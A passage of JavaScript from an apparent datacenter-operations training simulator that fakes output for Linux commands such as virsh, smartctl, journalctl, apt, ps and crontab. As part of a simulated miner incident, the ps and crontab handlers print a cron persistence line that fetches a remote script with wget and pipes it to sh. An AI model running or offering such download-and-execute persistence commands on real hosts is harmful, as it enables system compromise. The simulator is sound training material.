      out.push('Model Number:                       ' + dm.model, 'Serial Number:                      ' + sn, 'Firmware Version:                   ' + dm.fw, 'Total NVM Capacity:                 ' + (drv.gb * 1e9).toLocaleString('en-US') + ' [' + (drv.gb / 1000).toFixed(2) + ' TB]', '', '=== START OF SMART DATA SECTION ===');
      out.push({ t: 'SMART overall-health self-assessment test result: ' + (bad ? 'FAILED!' : 'PASSED'), c: bad ? 'err' : 'ok' });
      if (bad) out.push({ t: '- NVM subsystem reliability has been degraded', c: 'err' }, { t: '- media has been placed in read only mode', c: 'err' });
      out.push('', 'SMART/Health Information (NVMe Log 0x02)', 'Critical Warning:                   ' + (bad ? '0x0c' : '0x00'), 'Temperature:                        ' + temp + ' Celsius', 'Available Spare:                    ' + (bad ? '3%' : '100%'), 'Percentage Used:                    ' + (bad ? '100%' : Math.min(9, Math.floor(hours / 8000)) + '%'), 'Power On Hours:                     ' + hours.toLocaleString('en-US'), 'Unsafe Shutdowns:                   ' + (3 + hash(dev.id + n) % 9), 'Media and Data Integrity Errors:    ' + (bad ? (1000 + hash(dev.id) % 9000).toLocaleString('en-US') : '0'));
      return env.lines(out);
    }
    if (drv.iface === 'SAS') {
      out.push('Vendor:               SEAGATE', 'Product:              ' + dm.model.replace('SEAGATE ', ''), 'Revision:             ' + dm.fw, 'User Capacity:        ' + (drv.gb * 1e9).toLocaleString('en-US') + ' bytes [' + (drv.gb / 1000).toFixed(1) + ' TB]', 'Rotation Rate:        10500 rpm', 'Form Factor:          2.5 inches', 'Serial number:        ' + sn, 'Transport protocol:   SAS (SPL-4)', '', '=== START OF READ SMART DATA SECTION ===');
      out.push({ t: 'SMART Health Status: ' + (bad ? 'FAILURE PREDICTION THRESHOLD EXCEEDED: ascq=0x5 [asc=5d, ascq=5]' : 'OK'), c: bad ? 'err' : 'ok' });
      out.push('', 'Current Drive Temperature:     ' + temp + ' C', 'Accumulated power on time, hours:minutes ' + hours + ':' + z2(hash(dev.id) % 60), 'Elements in grown defect list: ' + (bad ? 1871 + hash(dev.id) % 900 : 0));
      return env.lines(out);
    }
    out.push('Device Model:     ' + dm.model, 'Serial Number:    ' + sn, 'Firmware Version: ' + dm.fw, 'User Capacity:    ' + (drv.gb * 1e9).toLocaleString('en-US') + ' bytes [' + (drv.gb >= 1000 ? (drv.gb / 1000).toFixed(2) + ' TB' : drv.gb + ' GB') + ']', 'Sector Size:      512 bytes logical/physical', 'Rotation Rate:    ' + (drv.media === 'SSD' ? 'Solid State Device' : '7200 rpm'), 'Form Factor:      2.5 inches', 'SATA Version is:  SATA 3.3, 6.0 Gb/s (current: 6.0 Gb/s)', 'SMART support is: Available - device has SMART capability.', 'SMART support is: Enabled', '', '=== START OF READ SMART DATA SECTION ===');
    out.push({ t: 'SMART overall-health self-assessment test result: ' + (bad ? 'FAILED!' : 'PASSED'), c: bad ? 'err' : 'ok' });
    if (bad) out.push({ t: 'Drive failure expected in less than 24 hours. SAVE ALL DATA.', c: 'err' });
    out.push('', 'ID# ATTRIBUTE_NAME          FLAG     VALUE WORST THRESH TYPE      UPDATED  WHEN_FAILED RAW_VALUE');
    const realloc = bad ? 2000 + hash(dev.id + n) % 6000 : 0;
    out.push(bad ? { t: '  5 Reallocated_Sector_Ct   0x0033   001   001   010    Pre-fail  Always   FAILING_NOW ' + realloc, c: 'err' } : '  5 Reallocated_Sector_Ct   0x0033   100   100   010    Pre-fail  Always       -       0');
    out.push('  9 Power_On_Hours          0x0032   ' + lpad(Math.max(1, 100 - Math.floor(hours / 8760)), 3).replace(/ /g, '0') + '   099   000    Old_age   Always       -       ' + hours);
    out.push(' 12 Power_Cycle_Count       0x0032   099   099   000    Old_age   Always       -       ' + (6 + hash(dev.id) % 20));
    if (drv.media === 'SSD') out.push(bad ? { t: '177 Wear_Leveling_Count     0x0013   003   003   005    Pre-fail  Always   FAILING_NOW ' + (5800 + hash(dev.id) % 300), c: 'err' } : '177 Wear_Leveling_Count     0x0013   099   099   005    Pre-fail  Always       -       ' + Math.floor(hours / 1000));
    else out.push(bad ? { t: '197 Current_Pending_Sector  0x0012   001   001   000    Old_age   Always       -       ' + (400 + hash(dev.id) % 900), c: 'err' } : '197 Current_Pending_Sector  0x0012   100   100   000    Old_age   Always       -       0');
    out.push('194 Temperature_Celsius     0x0022   ' + lpad(100 - temp, 3).replace(/ /g, '0') + '   052   000    Old_age   Always       -       ' + temp);
    out.push('199 UDMA_CRC_Error_Count    0x003e   100   100   000    Old_age   Always       -       0');
    env.lines(out);
  }

  // ---------------- virsh ----------------
  function cmdVirsh(env, argv) {
    const { state, dev } = sh(env);
    const sub = argv[1];
    const incoming = T.cluster.incoming(state, dev.id);
    const list = vms().ofHost(state, dev.id).concat(incoming);
    const ids = {};
    let next = 1;
    for (const c of list) if (vms().state(state, c) !== 'shut off') ids[c.id] = next++;
    if (!sub || sub === 'help') {
      return env.lines(['Uso: virsh <comando> [args]', '  list [--all]          lista as VMs', '  dominfo <vm>          detalhes da VM', '  start <vm>            liga', '  shutdown <vm>         desliga (ACPI)', '  destroy <vm>          desliga à força', '  reset <vm>            reinicia à força (útil para VM travada)', '  suspend|resume <vm>   pausa / retoma', '  console <vm>          console serial da VM', '  migrate --live [--copy-storage-all] <vm> qemu+ssh://<host>/system', '  domjobinfo <vm>       progresso da migração']);
    }
    if (sub === 'list') {
      const all = argv.includes('--all');
      // No destino de uma live migration, o libvirt mostra a VM pausada até o switchover.
      const stOf = (c) => (incoming.includes(c) ? 'paused' : vms().state(state, c));
      const rows = list.filter((c) => all || stOf(c) !== 'shut off').map((c) => [ids[c.id] ? String(ids[c.id]) : '-', vms().name(state, c), stOf(c)]);
      const lines = table(['Id', 'Name', 'State'], rows, null, 3).map((l) => ' ' + l);
      env.out(lines[0]);
      env.out('-'.repeat(Math.max(lines[0].length, 30)));
      for (const l of lines.slice(1)) env.out(l, /crashed/.test(l) ? 'err' : /paused|shut off/.test(l) ? 'warn' : null);
      env.out('');
      return;
    }
    const q = sub === 'migrate' ? argv.slice(2).find((a) => !a.startsWith('-')) : argv[2];
    if (!q) return env.err('error: command \'' + sub + '\' requires <domain> option');
    const c = vms().find(state, dev.id, q) || list.find((x) => vms().name(state, x) === String(q).toLowerCase() || String(ids[x.id]) === q);
    if (!c) return env.err("error: failed to get domain '" + q + "'");
    const name = vms().name(state, c);
    if (sub === 'domjobinfo') return T.cluster.domjobinfo(env, c);
    if (incoming.includes(c)) return env.err("error: Requested operation is not valid: domain '" + name + "' has an incoming migration job");
    if (sub === 'migrate') return T.cluster.migrate(env, argv, c);
    const act = { start: vms().start, reset: vms().reset, destroy: vms().destroy, shutdown: vms().shutdown, suspend: vms().suspend, resume: vms().resume }[sub];
    if (act) {
      const r = act(state, c);
      if (!r.ok) return env.lines(r.msg.split('\n'), 'err');
      env.out(r.msg);
      env.out('');
      return;
    }
    if (sub === 'dominfo') {
      const st = vms().state(state, c);
      return env.lines([
        'Id:             ' + (ids[c.id] || '-'),
        'Name:           ' + name,
        'UUID:           ' + [8, 4, 4, 4, 12].map((n, i) => T.code('uuid' + c.id + i, n, '0123456789abcdef')).join('-'),
        'OS Type:        hvm',
        'State:          ' + st + (st === 'paused' ? ' (' + (vms().pauseReason(state, c) === 'ioerror' ? 'I/O error' : 'user') + ')' : st === 'crashed' ? ' (panicked)' : ''),
        'CPU(s):         ' + c.req.vcpu,
        'Max memory:     ' + c.req.ramGB * 1048576 + ' KiB',
        'Used memory:    ' + (st === 'shut off' ? 0 : c.req.ramGB * 1048576) + ' KiB',
        'Persistent:     yes',
        'Autostart:      enable',
        'Managed save:   no',
        'Security model: apparmor',
        'Security DOI:   0',
        '',
        '(cliente: ' + c.client + ' · VLAN ' + c.vlan + ' · ' + c.req.storageGB + ' GB de disco)',
      ].map((l) => (/^State: .*(crashed|paused|shut)/.test(l) ? { t: l, c: 'warn' } : l)));
    }
    if (sub === 'console') {
      if (vms().state(state, c) === 'shut off') return env.err('error: The domain is not running');
      env.out('Connected to domain \'' + name + '\'');
      env.out('Escape character is ^] (Ctrl + ])');
      if (vms().state(state, c) === 'crashed') env.lines(['[1203441.993812] Kernel panic - not syncing: Out of memory and no killable processes...', '[1203441.994105] ---[ end Kernel panic - not syncing: Out of memory and no killable processes... ]---'], 'err');
      else env.out(name + ' login: ');
      env.dim('(VM do cliente: você não tem as credenciais. Sessão encerrada com ^].)');
      return;
    }
    return env.err('error: unknown command: \'' + sub + '\'');
  }

  function cmdSystemctl(env, argv) {
    const { state, dev } = sh(env);
    const sub = argv[1], unit = (argv[2] || '').replace(/\.service$/, '');
    if (sub === 'status' || sub === 'is-active') {
      const known = { libvirtd: 'libvirt legacy monolithic daemon', ssh: 'OpenBSD Secure Shell server', 'systemd-journald': 'Journal Service', cron: 'Regular background program processing daemon' };
      if (!known[unit]) return env.err('Unit ' + unit + '.service could not be found.');
      if (sub === 'is-active') return env.out('active');
      const since = T.clock(dev.bootAt != null ? dev.bootAt : state.time.hour, 40);
      return env.lines(['● ' + unit + '.service - ' + known[unit], '     Loaded: loaded (/usr/lib/systemd/system/' + unit + '.service; enabled; preset: enabled)', '     Active: active (running) since ' + since.dow + ' ' + since.Y + '-' + z2(since.M) + '-' + z2(since.D) + ' ' + z2(since.hh) + ':' + z2(since.mm) + ':' + z2(since.ss) + ' -03', '   Main PID: ' + (1000 + hash(unit) % 900) + ' (' + unit + ')']);
    }
    if (['restart', 'start', 'stop', 'reload'].includes(sub)) {
      if (!unit) return env.err('Too few arguments.');
      if (sub === 'stop' && (unit === 'ssh' || unit === 'libvirtd')) return env.err('(bloqueado no simulador: isso derrubaria sua sessão/VMs)');
      return;
    }
    if (sub === '--failed' || sub === 'list-units') return env.lines(['  UNIT LOAD ACTIVE SUB DESCRIPTION', '0 loaded units listed.']);
    return env.err('Unknown command verb \'' + (sub || '') + '\'.');
  }
  function cmdJournalctl(env, argv) {
    const { state, dev } = sh(env);
    const args = argv.slice(1);
    const u = diskUsage(state, dev);
    if (args.includes('--disk-usage')) return env.out('Archived and active journals take up ' + human(u.journal) + ' in the file system.', u.full ? 'warn' : null);
    const vac = args.find((a) => a.startsWith('--vacuum-size') || a.startsWith('--vacuum-time') || a.startsWith('--vacuum-files'));
    if (vac) {
      const mid = T.code('mid' + dev.id, 32, '0123456789abcdef');
      const freed = Math.max(0, u.journal - 0.49);
      const n = Math.max(1, Math.min(6, Math.round(freed * 2)));
      for (let i = 0; i < n; i++) env.out('Deleted archived journal /var/log/journal/' + mid + '/system@' + T.code('j' + i + dev.id, 32, '0123456789abcdef') + '-' + T.code('k' + i, 16, '0123456789abcdef') + '.journal (' + human(freed / n) + ').');
      env.out('Vacuuming done, freed ' + human(freed) + ' of archived journals from /var/log/journal/' + mid + '.');
      DCT.sim.incidents.freeDisk(state, dev.id);
      dev._vacuumed = state.time.hour;
      return;
    }
    const opts = {};
    const pi = args.findIndex((a) => a === '-p' || a.startsWith('--priority'));
    if (pi >= 0) opts.prio = (args[pi].includes('=') ? args[pi].split('=')[1] : args[pi + 1] || 'err').replace(/\.\..*/, '');
    if (args.includes('-k') || args.includes('--dmesg')) opts.kernel = true;
    const ui = args.indexOf('-u');
    if (ui >= 0) opts.unit = (args[ui + 1] || '').replace(/\.service$/, '');
    let lines = journalLines(state, dev, opts);
    const ni = args.findIndex((a) => a === '-n' || /^-n\d+$/.test(a) || a.startsWith('--lines'));
    if (args.some((a) => /^-[a-z]*e/.test(a)) || ni >= 0) {
      const n = ni >= 0 ? +(args[ni].replace(/^-n|--lines=?/, '') || args[ni + 1]) || 10 : 1000;
      lines = lines.slice(-n);
    }
    if (!lines.length) return env.out('-- No entries --');
    env.lines(lines);
  }
  function cmdTop(env) {
    const { state, dev, sp } = sh(env);
    const mu = memUse(env);
    const l = load(env);
    const c = env.now();
    const run = vms().ofHost(state, dev.id).filter((x) => vms().state(state, x) !== 'shut off');
    env.lines([
      'top - ' + z2(c.hh) + ':' + z2(c.mm) + ':' + z2(c.ss) + ' up ' + (function (u) { return u.d ? u.d + (u.d === 1 ? ' day, ' : ' days, ') + String(u.h).padStart(2, ' ') + ':' + z2(c.mm) : String(u.h).padStart(2, ' ') + ':' + z2(c.mm); })(T.uptimeText(Math.max(0, state.time.hour - (dev.bootAt || 0)))) + ',  1 user,  load average: ' + l.l1 + ', ' + l.l5 + ', ' + l.l15,
      'Tasks: ' + (412 + run.length * 3) + ' total,   1 running, ' + (411 + run.length * 3) + ' sleeping,   0 stopped,   0 zombie',
      '%Cpu(s): ' + (l.util * 100 * 0.6).toFixed(1) + ' us,  ' + (l.util * 6).toFixed(1) + ' sy,  0.0 ni, ' + (100 - l.util * 66).toFixed(1) + ' id,  0.0 wa,  0.0 hi,  0.1 si,  0.0 st',
      'MiB Mem : ' + (mu.total * 1024).toFixed(1) + ' total, ' + (mu.free * 1024).toFixed(1) + ' free, ' + (mu.used * 1024).toFixed(1) + ' used, ' + (mu.cache * 1024).toFixed(1) + ' buff/cache',
      '',
      '    PID USER      PR  NI    VIRT    RES    SHR S  %CPU  %MEM     TIME+ COMMAND',
    ]);
    const mn = miner(state, dev);
    if (mn) env.out(lpad(mn.pid, 7) + ' root      20   0 2418332 1.9g    2216 R ' + lpad((sp.vcpu * 38).toFixed(1), 5) + '   0.8 ' + lpad(Math.max(1, state.time.hour - mn.openedAt) * 37 + ':12.06', 9) + ' kdevtmpfsi', 'err');
    run.forEach((x) => {
      const st = vms().state(state, x);
      const cpu = st === 'running' ? x.req.vcpu * 55 * (1 + (hash(x.id + state.time.hour) % 40) / 100) : st === 'crashed' ? x.req.vcpu * 100 : 0;
      env.out(lpad(2200 + hash(x.id) % 900, 7) + ' libvirt+  20   0 ' + lpad(Math.round(x.req.ramGB * 1.06) + 'g', 7) + ' ' + lpad(x.req.ramGB + 'g', 6) + '  26412 ' + (st === 'paused' ? 'S' : 'R') + ' ' + lpad(cpu.toFixed(1), 5) + ' ' + lpad((100 * x.req.ramGB / mu.total).toFixed(1), 5) + ' ' + lpad(Math.floor(state.time.hour % 1000) + ':' + z2(hash(x.id) % 60) + '.' + z2(hash(x.id + 1) % 99), 9) + ' qemu-system-x86', st === 'crashed' ? 'err' : null);
    });
    env.out('   1873 root      20   0 1784312  41236  25600 S   0.7   0.0   4:12.58 libvirtd');
    env.out('    612 root      19  -1  ' + (u0(state, dev)) + '  28400 S   0.3   0.0   1:02.11 systemd-journal');
    void sp;
  }
  /** Minerador rodando neste host (incidente aberto e processo vivo). */
  function miner(state, dev) {
    const i = state.incidents.find((x) => x.kind === 'host_compromise' && x.targetId === dev.id && x.status === 'open');
    return i && i.killed == null ? i : null;
  }
  function cmdPs(env) {
    const { state, dev, sp } = sh(env);
    const mn = miner(state, dev);
    env.out('USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND');
    env.out('root           1  0.0  0.0 167744 13092 ?        Ss   ' + 'ago01   0:41 /sbin/init');
    env.out('root         612  0.0  0.0  80412 28400 ?        S<s  ago01   1:02 /usr/lib/systemd/systemd-journald');
    env.out('root        1104  0.0  0.0  12020  7936 ?        Ss   ago01   0:00 sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups');
    env.out('root        1873  0.7  0.0 1784312 41236 ?       Ssl  ago01   4:12 /usr/sbin/libvirtd --timeout 120');
    for (const c of vms().ofHost(state, dev.id)) env.out('libvirt+ ' + lpad(2200 + hash(c.id) % 900, 7) + ' ' + lpad((c.req.vcpu * 50 / sp.vcpu).toFixed(1), 4) + '  1.2 ' + lpad(Math.round(c.req.ramGB * 1.06 * 1048576), 7) + ' ' + lpad(c.req.ramGB * 1048576, 7) + ' ?        Sl   ago01  ' + lpad(Math.floor(state.time.hour % 1000) + ':' + z2(hash(c.id) % 60), 6) + ' /usr/bin/qemu-system-x86_64 -name guest=' + vms().name(state, c));
    if (mn) {
      env.out('root     ' + lpad(mn.pid, 7) + ' ' + lpad((sp.vcpu * 38).toFixed(0), 4) + '  0.8 2418332 1992216 ?       Ssl  ' + 'hoje  ' + lpad(Math.max(1, state.time.hour - mn.openedAt) * 37, 4) + ':12 /tmp/.X11-unix/kdevtmpfsi', 'err');
      env.out('root     ' + lpad(mn.pid - 37, 7) + '  0.0  0.0   4612  1536 ?        S    hoje     0:00 /bin/sh -c wget -q -O - http://198.51.100.77/ldr.sh | sh', 'warn');
    }
  }
  function cmdKill(env, argv) {
    const { state, dev } = env;
    const mn = state.incidents.find((x) => x.kind === 'host_compromise' && x.targetId === dev.id && x.status === 'open');
    const cmd = argv[0];
    const targets = argv.slice(1).filter((a) => !a.startsWith('-'));
    if (!targets.length) return env.err(cmd === 'kill' ? 'kill: usage: kill [-s sigspec | -n signum | -sigspec] pid | jobspec ... or kill -l [sigspec]' : cmd + ': no process name specified');
    for (const t of targets) {
      const hit = mn && mn.killed == null && (cmd === 'kill' ? +t === mn.pid : /kdevtmpfsi/.test(t));
      if (hit) { DCT.sim.security.killMiner(state, dev.id); continue; }
      if (cmd === 'kill' && /^\d+$/.test(t)) { if (+t === 1 || +t === 1873 || +t === 612) return env.err('(recusado pelo NOC: processo essencial do host)'); return env.err('bash: kill: (' + t + ') - No such process'); }
      if (cmd !== 'kill') return env.err(cmd + ': ' + t + ': no process found');
      return env.err('bash: kill: ' + t + ': arguments must be process or job IDs');
    }
  }
  function cmdCrontab(env, argv) {
    const { state, dev } = env;
    const mn = state.incidents.find((x) => x.kind === 'host_compromise' && x.targetId === dev.id && x.status === 'open');
    if (argv.includes('-l')) {
      if (mn && !mn.cron) return env.out('* * * * * wget -q -O - http://198.51.100.77/ldr.sh | sh > /dev/null 2>&1', 'err');
      return env.out('no crontab for root');
    }
    if (argv.includes('-r')) {
      if (mn && !mn.cron) { DCT.sim.security.removeCron(state, dev.id); return; }
      return env.out('no crontab for root');
    }
    if (argv.includes('-e')) return env.dim('(editor não disponível no simulador: use crontab -l para ver e crontab -r para apagar)');
    return env.err('crontab: usage error: file name must be specified for replace');
  }
  /** apt: boletins de segurança do DCT.sim.security viram pacotes a atualizar. */
  function cmdApt(env, argv) {
    const { state, dev } = env;
    const SEC = DCT.sim.security;
    const SD = DCT.data.security;
    const sub = argv.slice(1).find((a) => !a.startsWith('-'));
    const pend = SEC.ensure(state).advisories.filter((a) => SEC.hostStatus(state, a, dev.id) === 'vulnerable');
    const pkgs = [...new Set(pend.map((a) => SD.advisories[a.kind].pkg))];
    const ver = (pkg) => ({ 'openssh-server': '1:9.6p1-3ubuntu13.' + (5 + hash(pkg) % 4), 'linux-image-generic': '6.8.0.' + (49 + hash(pkg) % 9) + '.' + (49 + hash(pkg) % 9), 'libvirt-daemon-system': '10.0.0-2ubuntu8.' + (4 + hash(pkg) % 3) })[pkg] || '1.0';
    if (sub === 'update') {
      env.lines(CUR.repo.concat(['Reading package lists... Done', 'Building dependency tree... Done', 'Reading state information... Done']));
      return env.out(pkgs.length ? pkgs.length + ' package' + (pkgs.length > 1 ? 's' : '') + ' can be upgraded. Run \'apt list --upgradable\' to see ' + (pkgs.length > 1 ? 'them' : 'it') + '.' : 'All packages are up to date.', pkgs.length ? 'warn' : 'ok');
    }
    if (sub === 'list') {
      env.out('Listing... Done');
      for (const p of pkgs) env.out(p + '/' + CUR.suite + ' ' + ver(p) + ' amd64 [upgradable from: ' + ver(p).replace(/\.(\d+)$/, (m, n) => '.' + (n - 2)) + ']', 'warn');
      return;
    }
    const only = sub === 'install' ? argv.slice(2).find((a) => !a.startsWith('-')) : null;
    if (sub === 'upgrade' || sub === 'full-upgrade' || sub === 'dist-upgrade' || (sub === 'install' && only)) {
      if (sub === 'install' && !argv.includes('--only-upgrade') && !pkgs.includes(only)) return env.out(only + ' is already the newest version.');
      const done = SEC.aptUpgrade(state, dev.id, only);
      env.lines(['Reading package lists... Done', 'Building dependency tree... Done', 'Reading state information... Done', 'Calculating upgrade... Done']);
      if (!done.length) return env.out('0 upgraded, 0 newly installed, 0 to remove and 0 not upgraded.');
      env.out(done.length + ' upgraded, 0 newly installed, 0 to remove and 0 not upgraded.');
      for (const d of done) { env.out('Unpacking ' + d.pkg + ' (' + ver(d.pkg) + ') ...'); env.out('Setting up ' + d.pkg + ' (' + ver(d.pkg) + ') ...'); }
      if (done.some((d) => d.pkg === 'openssh-server')) env.out('Restarting ssh.service: sshd reiniciado (sua sessão continua).', 'dim');
      if (done.some((d) => d.pkg === 'libvirt-daemon-system')) env.out('Restarting libvirtd.service: as VMs em execução não param.', 'dim');
      if (done.some((d) => d.reboot)) {
        env.out('');
        env.out('Pending kernel upgrade!', 'warn');
        env.out('Running kernel version:', 'warn');
        env.out('  ' + KERNEL, 'warn');
        env.out('The currently running kernel version is not the expected kernel version ' + ver('linux-image-generic').split('.').slice(0, 4).join('.').replace(/^6\.8\.0\./, '6.8.0-') + '-generic.', 'warn');
        env.out('Reinicie o host para carregar o kernel novo (as VMs param ~1 h; migre-as antes se puder).', 'dim');
      }
      return;
    }
    return env.err('apt: use apt update · apt list --upgradable · apt upgrade · apt install --only-upgrade <pacote>');
  }
  /** dnf (RHEL): mesmos boletins do apt, com os nomes de pacote do Red Hat. */
  function cmdDnf(env, argv) {
    const { state, dev } = env;
    const SEC = DCT.sim.security;
    const SD = DCT.data.security;
    const RPM = { 'openssh-server': 'openssh-server.x86_64', 'linux-image-generic': 'kernel.x86_64', 'libvirt-daemon-system': 'libvirt-daemon.x86_64' };
    const VER = { 'openssh-server': '8.7p1-38.el9_4.4', 'linux-image-generic': '5.14.0-427.42.1.el9_4', 'libvirt-daemon-system': '10.0.0-6.7.el9_4' };
    const sub = argv.slice(1).find((a) => !a.startsWith('-'));
    const pend = SEC.ensure(state).advisories.filter((a) => SEC.hostStatus(state, a, dev.id) === 'vulnerable');
    const pkgs = [...new Set(pend.map((a) => SD.advisories[a.kind].pkg))];
    const head = ['Updating Subscription Management repositories.', 'Last metadata expiration check: 0:41:12 ago on ' + T.linuxDate(env.now()) + '.'];
    if (sub === 'check-update' || sub === 'list' || sub === 'updateinfo') {
      env.lines(head);
      if (!pkgs.length) return;
      env.out('');
      for (const p of pkgs) env.out(pad(RPM[p] || p, 40) + pad(VER[p] || '1.0-1.el9', 30) + 'rhel-9-for-x86_64-baseos-rpms', 'warn');
      return;
    }
    if (sub === 'upgrade' || sub === 'update') {
      const only = argv.slice(2).find((a) => !a.startsWith('-'));
      const want = only ? Object.keys(RPM).find((k) => RPM[k].startsWith(only) || k === only) : null;
      env.lines(head);
      const done = SEC.aptUpgrade(state, dev.id, want || null);
      if (!done.length) { env.lines(['Dependencies resolved.', 'Nothing to do.', 'Complete!']); return; }
      env.lines(['Dependencies resolved.', '================================================================================', ' Package                Arch     Version                    Repository     Size', '================================================================================', 'Upgrading:']);
      for (const d of done) env.out(' ' + pad((RPM[d.pkg] || d.pkg).replace('.x86_64', ''), 22) + ' x86_64   ' + pad(VER[d.pkg] || '1.0', 26) + ' rhel-9-baseos  ' + (2 + hash(d.pkg) % 9) + '.1 M');
      env.lines(['', 'Transaction Summary', '================================================================================', 'Upgrade  ' + done.length + ' Package(s)', '', 'Running transaction', 'Complete!'], null);
      if (done.some((d) => d.reboot)) env.dim('(kernel novo instalado: vale depois do reboot · needs-restarting -r)');
      return;
    }
    if (sub === 'needs-restarting' || argv[0] === 'needs-restarting') return env.out('Reboot is required to fully utilize these updates.');
    return env.err('dnf: use dnf check-update · dnf upgrade [-y] · dnf upgrade <pacote>');
  }
  const u0 = (state, dev) => lpad(Math.round(80000 + diskUsage(state, dev).journal * 10), 6) + '  ' + lpad(40000, 5);

  function cmdIpmitool(env, argv) {
    const B = DCT.term.bmcData;
    const args = argv.slice(1).filter((a, i, arr) => !['-I', '-H', '-U', '-P'].includes(a) && !['-I', '-H', '-U', '-P'].includes(arr[i - 1]));
    const sub = args.join(' ');
    if (/^(sdr|sdr list|sensor|sdr elist)/.test(sub)) return env.lines(B.sdr(env));
    if (/^sel( list| elist)?$/.test(sub)) return sub === 'sel' ? env.lines(['SEL Information', 'Version          : 1.5 (v1.5, v2 compliant)', 'Entries          : ' + B.selEntries(env).length, 'Free Space       : 63184 bytes']) : env.lines(B.selList(env));
    if (/^chassis status/.test(sub)) return env.lines(B.chassis(env));
    if (/^(power status|chassis power status)/.test(sub)) return env.out('Chassis Power is on');
    if (/^lan print/.test(sub)) return env.lines(B.lanPrint(env));
    if (/^(mc info|bmc info)/.test(sub)) return env.lines(B.mcInfo(env));
    return env.lines(['Commands:', '\tsdr / sensor     sensores', '\tsel list         log de eventos do BMC', '\tchassis status   estado do chassi', '\tlan print 1      rede do BMC', '\tmc info          firmware do BMC']);
  }

  function confirmHost(env, action, fn) {
    const host = T.hostName(env.dev);
    env.warn('W: molly-guard: SSH session detected!');
    env.out('Please type in hostname of the machine to ' + action + ':');
    env.ctx.pending = (e2, line) => {
      if (line.trim() !== host) { e2.out('Good thing I asked; I won\'t ' + action + ' ' + host + ' ...', 'warn'); return; }
      fn(e2);
    };
  }

  T.shells.linux = {
    prompt(env) {
      const ctx = env.ctx;
      if (useDistro(env.dev) === DISTROS.rhel) return '[' + (ctx.user || 'root') + '@' + T.hostName(env.dev) + ' ' + (ctx.cwd && ctx.cwd !== '~' ? ctx.cwd.split('/').pop() || '/' : '~') + ']' + (ctx.user && ctx.user !== 'root' ? '$ ' : '# ');
      return (ctx.user || 'root') + '@' + T.hostName(env.dev) + ':' + (ctx.cwd || '~') + (ctx.user && ctx.user !== 'root' ? '$ ' : '# ');
    },
    banner(env) {
      const { state, dev } = env;
      const c = env.now();
      if (env.ctx.console) return;
      useDistro(dev);
      env.lines(CUR.welcome(KERNEL, T.hostName(dev)));
      if (CUR !== DISTROS.ubuntu) env.out('');
      const u = diskUsage(state, dev);
      const mu = memUse(env);
      // landscape-sysinfo é coisa do Ubuntu
      if (CUR === DISTROS.ubuntu) env.lines(['  System information as of ' + T.linuxDate(c), '', '  System load:  ' + load(env).l1 + '              Processes:             ' + (412 + vms().ofHost(state, dev.id).length * 3), '  Usage of /:   ' + (100 * u.used / u.rootGB).toFixed(1) + '% of ' + human(u.rootGB) + 'B   Users logged in:       0', '  Memory usage: ' + Math.round(100 * mu.used / mu.total) + '%                IPv4 address for br0: ' + (T.primaryIp(state, dev) || '-'), '']);
      if (u.full) env.warn('  => / is using 100.0% of ' + human(u.rootGB) + 'B');
      const crashed = vms().ofHost(state, dev.id).filter((x) => vms().state(state, x) !== 'running');
      if (crashed.length) env.warn('  => ' + crashed.length + ' VM(s) fora do estado running (veja: virsh list --all)');
      env.out('Last login: ' + T.linuxDate(T.clock(Math.max(0, state.time.hour - 30), 1200)).replace(' -03', '') + ' from ' + T.NOC.ip);
    },
    help,
    exec(env, argv) {
      const { state } = env;
      const cmd = argv[0];
      const dev = env.dev;
      useDistro(dev);
      // Gerenciador de pacotes de cada família
      if ((cmd === 'apt' || cmd === 'apt-get') && CUR.pkg === 'dnf') return env.err('bash: ' + cmd + ': command not found... (RHEL usa dnf: dnf check-update · dnf upgrade)');
      if ((cmd === 'dnf' || cmd === 'yum') && CUR.pkg === 'apt') return env.err("Command '" + cmd + "' not found (" + (CUR === DISTROS.debian ? 'Debian' : 'Ubuntu') + ' usa apt: apt update · apt upgrade)');
      if (cmd === 'dnf' || cmd === 'yum') return cmdDnf(env, argv);
      switch (cmd) {
        case 'help': return help(env);
        case 'hostname': return env.out(T.hostName(dev));
        case 'uname': return cmdUname(env, argv);
        case 'uptime': case 'w': return cmdUptime(env, argv);
        case 'whoami': return env.out(env.ctx.user || 'root');
        case 'id': return env.out('uid=0(root) gid=0(root) groups=0(root)');
        case 'date': return env.out(T.linuxDate(env.now()));
        case 'pwd': return env.out(env.ctx.cwd && env.ctx.cwd !== '~' ? env.ctx.cwd : '/root');
        case 'cd': env.ctx.cwd = !argv[1] || argv[1] === '~' ? '~' : argv[1].startsWith('/') ? argv[1] : (env.ctx.cwd && env.ctx.cwd !== '~' ? env.ctx.cwd + '/' : '/root/') + argv[1]; return;
        case 'ls': {
          const p = argv.filter((a) => !a.startsWith('-'))[1] || env.ctx.cwd || '~';
          const L = { '/var/log': 'alternatives.log  apt  auth.log  btmp  dmesg  dpkg.log  journal  kern.log  libvirt  syslog  wtmp', '/var/log/journal': T.code('mid' + dev.id, 32, '0123456789abcdef'), '/var/lib/libvirt/images': vms().ofHost(state, dev.id).map((c) => vms().name(state, c) + '.qcow2').join('  '), '/': 'bin  boot  dev  etc  home  lib  lib64  lost+found  media  mnt  opt  proc  root  run  sbin  srv  sys  tmp  usr  var', '~': '', '/root': '' };
          const k = p.replace(/\/$/, '') || '/';
          if (L[k] == null) return env.err("ls: cannot access '" + p + "': No such file or directory");
          return L[k] ? env.out(L[k]) : undefined;
        }
        case 'cat': case 'less': case 'more': return cmdCat(env, argv.filter((a) => !a.startsWith('-')));
        case 'tail': case 'head': {
          const f = argv.slice(1).find((a) => a.startsWith('/'));
          if (!f) return env.err(cmd + ': informe um arquivo (ex.: ' + cmd + ' -n 20 /var/log/syslog)');
          const tmp = [];
          const e2 = Object.assign({}, env, { out: (t, c) => tmp.push(c ? { t, c } : t), err: (t) => tmp.push({ t, c: 'err' }), lines: (arr, c) => arr.forEach((l) => tmp.push(c ? { t: l, c } : l)) });
          cmdCat(e2, ['cat', f]);
          const nm = argv.join(' ').match(/-n\s*(\d+)|-(\d+)/);
          const n = nm ? +(nm[1] || nm[2]) : 10;
          return env.lines(cmd === 'tail' ? tmp.slice(-n) : tmp.slice(0, n));
        }
        case 'lscpu': return cmdLscpu(env);
        case 'nproc': return env.out(String(DCT.sim.hw.specs(dev).vcpu));
        case 'free': return cmdFree(env, argv);
        case 'df': return cmdDf(env, argv);
        case 'du': return cmdDu(env, argv);
        case 'lsblk': return cmdLsblk(env, argv);
        case 'ip': return cmdIp(env, argv);
